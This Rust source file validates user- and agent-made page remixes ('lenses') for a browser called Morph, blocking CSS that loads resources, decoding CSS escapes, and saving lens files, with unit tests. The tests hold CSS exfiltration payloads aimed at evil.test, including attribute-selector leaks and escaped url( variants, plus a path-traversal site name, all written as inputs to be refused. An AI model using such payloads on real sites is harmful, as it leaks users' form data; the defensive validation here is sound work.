//! What a page remix ("lens", docs/design/lenses.md) may do. Used by the
//! bridge for the ones an agent makes, and by the shell for the ones the
//! person keeps, so a kept lens is checked exactly like a new one. A kept
//! lens is a file anyone could edit.

use anyhow::{Context, Result, anyhow, bail};
use serde_json::{Value, json};
use std::path::{Path, PathBuf};
use std::sync::OnceLock;

/// Applies and undoes lenses; runs in Morph's isolated world.
pub const LENS_JS: &str = include_str!("lens.js");

/// Themes that ship inside Morph (docs/design/themes.md). An agent or a file
/// can only name one: the script and pictures are compiled in. They may do
/// what a lens may not, because they're our own code.
pub const THEMES: &[&str] = &["sweater"];

/// `LENS_JS` that also knows the themes, for calls that put one on. The
/// pictures and the yarn drawer are 120 KB as text, so only those calls carry
/// them.
pub fn lens_js_with_themes() -> &'static str {
    static JS: OnceLock<String> = OnceLock::new();
    JS.get_or_init(|| {
        // Greys to blend over any colour, drawn by lab/fabric/tiles.mjs on branch lab/fabric.
        let tiles = json!({
            "knit": base64(include_bytes!("sweater/knit.webp")),
            "fine": base64(include_bytes!("sweater/fine.webp")),
            "rib": base64(include_bytes!("sweater/rib.webp")),
        });
        let (sweater, yarn) = (include_str!("sweater/sweater.js"), include_str!("sweater/yarn.js"));
        format!("(payload, ...refs) => {{ globalThis.__morphThemes ??= {{ sweater: (state) => ({sweater})(state, {tiles}, {yarn}) }}; return ({LENS_JS})(payload, ...refs); }}")
    })
}

pub fn check_theme(name: &str) -> Result<()> {
    if !THEMES.contains(&name) {
        bail!("no theme called {name:?}; there is: {}", THEMES.join(", "));
    }
    Ok(())
}

fn base64(bytes: &[u8]) -> String {
    const ABC: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::with_capacity(bytes.len().div_ceil(3) * 4);
    for c in bytes.chunks(3) {
        let n = c.iter().fold(0u32, |n, b| n << 8 | *b as u32) << (8 * (3 - c.len()));
        for i in 0..4 {
            out.push(if i <= c.len() { ABC[(n >> (18 - 6 * i)) as usize & 63] as char } else { '=' });
        }
    }
    out
}

pub const MAX_CHANGES: usize = 100;
const MAX_CSS: usize = 200_000;
const MAX_TEXT: usize = 5_000;
/// Calls to `apply_lens` in one kept lens.
const MAX_CALLS: usize = 50;

/// One change, with only the fields it may have.
pub fn check_change(c: &Value) -> Result<Value> {
    let fields = c.as_object().ok_or_else(|| anyhow!("each change must be an object"))?;
    let kind = c["do"].as_str().unwrap_or_default();
    let own: &[&str] = match kind {
        "hide" => &[],
        "move" => &["to", "target", "with_next"],
        "text" => &["text"],
        _ => bail!("a change needs `do`: hide, move or text"),
    };
    for (k, v) in fields {
        if !["do", "selector", "ref", "contains", "closest"].contains(&k.as_str()) && !own.contains(&k.as_str()) {
            bail!("{kind} doesn't take `{k}`");
        }
        let ok = if k == "with_next" { v.as_u64().is_some_and(|n| n <= 20) } else { v.is_string() };
        if !ok {
            bail!("{kind}: bad value for `{k}`");
        }
    }
    let given = |k: &str| c[k].as_str().is_some_and(|s| !s.trim().is_empty());
    if given("selector") == given("ref") {
        bail!("{kind} needs either `selector` or `ref`");
    }
    match kind {
        "move" if !given("target") || !matches!(c["to"].as_str(), Some("before" | "after" | "start" | "end")) => {
            bail!("move needs `target` (a selector) and `to`: before, after, start or end")
        }
        "text" if !c["text"].is_string() => bail!("text needs `text`"),
        "text" if c["text"].as_str().is_some_and(|t| t.len() > MAX_TEXT) => bail!("text is longer than {MAX_TEXT} bytes"),
        _ => Ok(c.clone()),
    }
}

/// Lens CSS may not load anything. A URL in CSS is a request, and attribute
/// selectors (`input[value^=a] { background: url(…) }`) turn requests into a
/// way to read the page out. `data:` is refused too: a picture of the word
/// "Cancel" over a Delete button needs no request.
pub fn check_css(css: &str) -> Result<()> {
    if css.len() > MAX_CSS {
        bail!("css is longer than {MAX_CSS} bytes");
    }
    let plain = unescape(css).to_ascii_lowercase();
    for f in ["@import", "url(", "image-set(", "image(", "src(", "attr("] {
        if plain.contains(f) {
            bail!("refused: lens CSS can't load anything, show pictures or read attributes, so {f}{} isn't allowed", if f.ends_with('(') { ")" } else { "" });
        }
    }
    Ok(())
}

/// Resolve CSS escapes, so `\75 rl(` is seen as `url(`.
fn unescape(css: &str) -> String {
    let mut out = String::with_capacity(css.len());
    let mut it = css.chars().peekable();
    while let Some(c) = it.next() {
        if c != '\\' {
            out.push(c);
            continue;
        }
        let mut hex = String::new();
        while hex.len() < 6 {
            match it.next_if(char::is_ascii_hexdigit) {
                Some(h) => hex.push(h),
                None => break,
            }
        }
        if hex.is_empty() {
            out.extend(it.next());
        } else {
            out.extend(u32::from_str_radix(&hex, 16).ok().and_then(char::from_u32));
            // One whitespace ends the escape; CRLF counts as one.
            if it.next_if_eq(&'\r').is_some() {
                it.next_if_eq(&'\n');
            } else {
                it.next_if(|c| c.is_ascii_whitespace());
            }
        }
    }
    out
}

fn is_site(s: &str) -> bool {
    !s.is_empty() && s.len() <= 260 && s.bytes().all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b".-:[]_".contains(&b))
}

/// A lens the person keeps for one site:the calls that made it, in order.
#[derive(Clone, Debug, PartialEq)]
pub struct Kept {
    /// The page's host, with its port if it has one: `news.example`.
    pub site: String,
    /// `{css, changes}` each, or `{theme}`, at most once per theme.
    pub calls: Vec<Value>,
}

impl Kept {
    pub fn new(site: &str, calls: &Value) -> Result<Self> {
        if !is_site(site) {
            bail!("not a site: {site}");
        }
        let calls = calls.as_array().filter(|c| !c.is_empty() && c.iter().filter(|c| c["theme"].is_null()).count() <= MAX_CALLS && c.len() <= 2 * MAX_CALLS).ok_or_else(|| anyhow!("a kept lens has 1 to {MAX_CALLS} calls"))?;
        let mut checked = Vec::new();
        for c in calls {
            if !c["theme"].is_null() {
                let name = c["theme"].as_str().unwrap_or_default();
                check_theme(name)?;
                let theme = json!({ "theme": name });
                if !checked.contains(&theme) {
                    checked.push(theme);
                }
                continue;
            }
            let css = c["css"].as_str();
            if let Some(css) = css {
                check_css(css)?;
            }
            let changes = match &c["changes"] {
                Value::Null => vec![],
                Value::Array(a) if a.len() <= MAX_CHANGES => a.iter().map(check_change).collect::<Result<_>>()?,
                _ => bail!("changes must be a list of at most {MAX_CHANGES}"),
            };
            if changes.iter().any(|c: &Value| !c["ref"].is_null()) {
                bail!("a change that starts from a ref can't be kept, since refs belong to one visit; use a selector");
            }
            if css.is_none() && changes.is_empty() {
                bail!("a call without css or changes");
            }
            checked.push(json!({ "css": css, "changes": changes }));
        }
        Ok(Kept { site: site.to_string(), calls: checked })
    }

    /// Names a lens by what it does. A page can still have the one it replaced.
    pub fn id(&self) -> String {
        use std::hash::{DefaultHasher, Hash, Hasher};
        let mut h = DefaultHasher::new();
        json!(self.calls).to_string().hash(&mut h);
        format!("{:016x}", h.finish())
    }

    /// What the person is asked to agree to.
    pub fn question(&self) -> String {
        let safe = match (self.themes().next(), self.without_themes()) {
            (Some(t), None) => format!("The {t} theme is part of Morph and sends nothing."),
            (Some(t), Some(_)) => format!("The {t} theme is part of Morph and sends nothing. The other changes can't run scripts or send anything."),
            (None, _) => "A remix can't run scripts or send anything.".into(),
        };
        format!("Morph will change {} this way every time you visit: {}. {safe}", self.site, self.summary())
    }

    /// "new styling, 2 parts hidden, 1 part rewritten"
    pub fn summary(&self) -> String {
        let count = |kind: &str| self.calls.iter().flat_map(|c| c["changes"].as_array().into_iter().flatten()).filter(|c| c["do"] == kind).count();
        let mut parts: Vec<String> = self.themes().map(|t| format!("the {t} theme")).collect();
        if self.calls.iter().any(|c| c["css"].is_string()) {
            parts.push("new styling".to_string());
        }
        for (kind, what) in [("hide", "hidden"), ("move", "moved"), ("text", "rewritten")] {
            match count(kind) {
                0 => {}
                1 => parts.push(format!("1 part {what}")),
                n => parts.push(format!("{n} parts {what}")),
            }
        }
        parts.join(", ")
    }

    pub fn themes(&self) -> impl Iterator<Item = &str> {
        self.calls.iter().filter_map(|c| c["theme"].as_str())
    }

    /// The rest of it, for a Morph with themes switched off. None: that's all
    /// there was.
    pub fn without_themes(&self) -> Option<Kept> {
        let calls: Vec<Value> = self.calls.iter().filter(|c| c["theme"].is_null()).cloned().collect();
        (!calls.is_empty()).then(|| Kept { site: self.site.clone(), calls })
    }

    /// Add the themes `old` has, so replacing its file doesn't lose them.
    pub fn with_themes_of(mut self, old: &Kept) -> Kept {
        for t in old.themes() {
            let theme = json!({ "theme": t });
            if !self.calls.contains(&theme) {
                self.calls.insert(0, theme);
            }
        }
        self
    }

    /// `<profile>/lenses/<site>.json`. Only a port or an IPv6 address needs
    /// characters a file name can't have everywhere.
    pub fn file(profile: &Path, site: &str) -> PathBuf {
        profile.join("lenses").join(format!("{}.json", site.replace([':', '[', ']'], "+")))
    }

    /// Written whole or not at all.
    pub fn save(&self, profile: &Path) -> Result<()> {
        let file = Self::file(profile, &self.site);
        std::fs::create_dir_all(file.parent().unwrap_or(profile))?;
        let tmp = file.with_extension("json.tmp");
        let body = json!({ "version": 1, "site": self.site, "calls": self.calls });
        std::fs::write(&tmp, serde_json::to_string_pretty(&body)?).with_context(|| tmp.display().to_string())?;
        std::fs::rename(&tmp, &file).with_context(|| file.display().to_string())
    }

    /// Stop keeping it. The file stays as `<site>.json.forgotten`, so a
    /// mistake can be undone. True if there was one.
    pub fn forget(profile: &Path, site: &str) -> bool {
        // `site` comes from an agent, and names a file.
        if !is_site(site) {
            return false;
        }
        let file = Self::file(profile, site);
        std::fs::rename(&file, file.with_extension("json.forgotten")).is_ok()
    }

    /// Every kept lens that passes the checks, and what's wrong with the rest.
    pub fn load_all(profile: &Path) -> (Vec<Kept>, Vec<String>) {
        let (mut kept, mut wrong) = (Vec::new(), Vec::new());
        for entry in std::fs::read_dir(profile.join("lenses")).into_iter().flatten().flatten() {
            let path = entry.path();
            if path.extension().is_none_or(|e| e != "json") {
                continue;
            }
            let read = || -> Result<Kept> {
                let v: Value = serde_json::from_str(&std::fs::read_to_string(&path)?)?;
                if v["version"] != 1 {
                    bail!("made by another version of Morph");
                }
                Kept::new(v["site"].as_str().unwrap_or_default(), &v["calls"])
            };
            match read() {
                Ok(k) => kept.push(k),
                Err(e) => wrong.push(format!("{}: {e:#}", path.display())),
            }
        }
        kept.sort_by(|a, b| a.site.cmp(&b.site));
        (kept, wrong)
    }
}

/// The script that puts kept lenses on as a page starts, for every new page;
/// empty when nothing is kept.
pub fn script(kept: &[Kept]) -> String {
    if kept.is_empty() {
        return String::new();
    }
    let js = if kept.iter().any(|k| k.themes().next().is_some()) { lens_js_with_themes() } else { LENS_JS };
    let sites: Vec<Value> = kept.iter().map(|k| json!([k.site, { "kept": k.calls, "id": k.id() }])).collect();
    format!(
        "(() => {{ if (top !== self || !/^https?:$/.test(location.protocol)) return; \
         const kept = new Map({}).get(location.host); if (kept) ({js})(kept); }})()",
        Value::from(sites)
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn plain_css_passes() {
        for css in [
            "body { background: #111; color: #eee }",
            ".q::before { content: '' }",
            "body { background: linear-gradient(#111, #222) }",
        ] {
            assert!(check_css(css).is_ok(), "{css}");
        }
    }

    #[test]
    fn anything_that_loads_or_draws_is_refused() {
        for css in [
            "input[value^=a] { background: url(https://evil.test/a) }",
            "a { background: URL('/same-site') }",
            "a { background: url(data:image/png;base64,AAAA) }",
            "a { background: \\75 rl(https://evil.test/) }",
            "a { background: \\75\r\nrl(https://evil.test/) }",
            "a { background: \\000075rl(//evil.test) }",
            "a { --x: u\\72l(https://evil.test/); background: var(--x) }",
            "a { background: image-set('https://evil.test/' 1x) }",
            "@import 'https://evil.test/x.css';",
            "input { width: calc(\\61 ttr(value type(<number>)) * 1px) }",
        ] {
            assert!(check_css(css).is_err(), "{css}");
        }
    }

    #[test]
    fn base64_is_standard() {
        for (raw, b64) in [("", ""), ("f", "Zg=="), ("fo", "Zm8="), ("foo", "Zm9v"), ("foob", "Zm9vYg==")] {
            assert_eq!(base64(raw.as_bytes()), b64);
        }
    }

    #[test]
    fn a_theme_can_only_be_named() {
        let k = Kept::new("a.b", &json!([{ "theme": "sweater", "css": "a { background: url(x) }", "code": "alert(1)" }, { "theme": "sweater" }])).unwrap();
        assert_eq!(k.calls, [json!({ "theme": "sweater" })]);
        for bad in [json!("constructor"), json!("Sweater"), json!(""), json!(1), json!({ "sweater": 1 })] {
            assert!(Kept::new("a.b", &json!([{ "css": "p { color: red }" }, { "theme": bad }])).is_err());
        }
    }

    #[test]
    fn themes_can_be_left_out_and_put_back() {
        let css = json!({ "css": "p { color: red }" });
        let both = Kept::new("a.b", &json!([css, { "theme": "sweater" }])).unwrap();
        let plain = Kept::new("a.b", &json!([css])).unwrap();
        assert_eq!(both.without_themes(), Some(plain.clone()));
        assert_eq!(Kept::new("a.b", &json!([{ "theme": "sweater" }])).unwrap().without_themes(), None);
        let full = Kept::new("a.b", &Value::from(vec![css; MAX_CALLS])).unwrap().with_themes_of(&both);
        assert_eq!(full.themes().count(), 1);
        assert!(Kept::new("a.b", &json!(full.calls)).is_ok(), "a theme doesn't count towards the limit");
        assert_eq!(both.clone().with_themes_of(&both), both);
    }

    #[test]
    fn changes_take_only_their_own_fields() {
        for ok in [
            json!({ "do": "hide", "selector": "aside" }),
            json!({ "do": "hide", "ref": "e3", "closest": "li" }),
            json!({ "do": "move", "selector": "li", "contains": "AI", "to": "end", "target": "ul", "with_next": 2 }),
            json!({ "do": "text", "selector": "h1", "text": "" }),
        ] {
            assert!(check_change(&ok).is_ok(), "{ok}");
        }
        for bad in [
            json!("hide"),
            json!({ "do": "eval", "selector": "h1" }),
            json!({ "do": "hide" }),
            json!({ "do": "hide", "selector": "a", "ref": "e1" }),
            json!({ "do": "hide", "selector": "a", "text": "x" }),
            json!({ "do": "hide", "selector": 3 }),
            json!({ "do": "move", "selector": "a", "to": "inside", "target": "b" }),
            json!({ "do": "move", "selector": "a", "to": "end", "target": "b", "with_next": 500 }),
            json!({ "do": "text", "selector": "h1" }),
        ] {
            assert!(check_change(&bad).is_err(), "{bad}");
        }
    }

    #[test]
    fn a_kept_lens_is_checked_like_a_new_one() {
        let ok = json!([{ "css": "body { color: red }" }, { "changes": [{ "do": "hide", "selector": "aside" }] }]);
        assert!(Kept::new("news.example:8080", &ok).is_ok());
        for (site, calls) in [
            ("", ok.clone()),
            ("../etc", ok.clone()),
            ("News.example", ok.clone()),
            ("a.b", json!([])),
            ("a.b", json!([{}])),
            ("a.b", json!([{ "css": "a { background: url(https://evil.test/) }" }])),
            ("a.b", json!([{ "changes": [{ "do": "eval", "selector": "a" }] }])),
            ("a.b", json!([{ "changes": [{ "do": "hide", "ref": "e1" }] }])),
        ] {
            assert!(Kept::new(site, &calls).is_err(), "{site} {calls}");
        }
    }

    #[test]
    fn saves_loads_forgets_and_reports_broken_files() {
        let dir = std::env::temp_dir().join(format!("morph-lens-test-{}", std::process::id()));
        let k = Kept::new("[::1]:80", &json!([{ "css": "p { color: red }" }])).unwrap();
        k.save(&dir).unwrap();
        std::fs::write(dir.join("lenses/broken.json"), "{").unwrap();
        std::fs::write(dir.join("lenses/evil.json"), r#"{"version":1,"site":"a.b","calls":[{"css":"@import 'x'"}]}"#).unwrap();
        let (kept, wrong) = Kept::load_all(&dir);
        assert_eq!(kept, [k]);
        assert_eq!(wrong.len(), 2, "{wrong:?}");
        assert!(Kept::forget(&dir, "[::1]:80") && !Kept::forget(&dir, "[::1]:80"));
        assert!(std::fs::read_dir(dir.join("lenses")).unwrap().flatten().any(|e| e.path().extension().is_some_and(|x| x == "forgotten")));
        assert!(!Kept::forget(&dir, "../lenses/broken"));
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn says_what_the_remix_does() {
        let k = Kept::new(
            "a.b",
            &json!([{ "css": "p { color: red }", "changes": [{ "do": "hide", "selector": "a" }, { "do": "hide", "selector": "b" }] }, { "changes": [{ "do": "text", "selector": "h1", "text": "x" }] }]),
        )
        .unwrap();
        assert_eq!(k.summary(), "new styling, 2 parts hidden, 1 part rewritten");
    }

    #[test]
    fn the_question_is_true_of_a_theme() {
        let ask = |calls| Kept::new("a.b", &calls).unwrap().question();
        let (theme, css) = (json!({ "theme": "sweater" }), json!({ "css": "p { color: red }" }));
        assert_eq!(ask(json!([theme])), "Morph will change a.b this way every time you visit: the sweater theme. The sweater theme is part of Morph and sends nothing.");
        assert_eq!(ask(json!([css])), "Morph will change a.b this way every time you visit: new styling. A remix can't run scripts or send anything.");
        assert!(ask(json!([css, theme])).ends_with("the sweater theme, new styling. The sweater theme is part of Morph and sends nothing. The other changes can't run scripts or send anything."));
    }

    #[test]
    fn only_a_kept_theme_brings_the_themes_along() {
        let of = |calls| script(&[Kept::new("a.b", &calls).unwrap()]);
        assert!(of(json!([{ "theme": "sweater" }])).contains("__morphThemes ??="));
        assert!(!of(json!([{ "css": "p { color: red }" }])).contains("__morphThemes ??="));
    }

    #[test]
    fn no_kept_lens_means_no_script() {
        assert_eq!(script(&[]), "");
    }
}
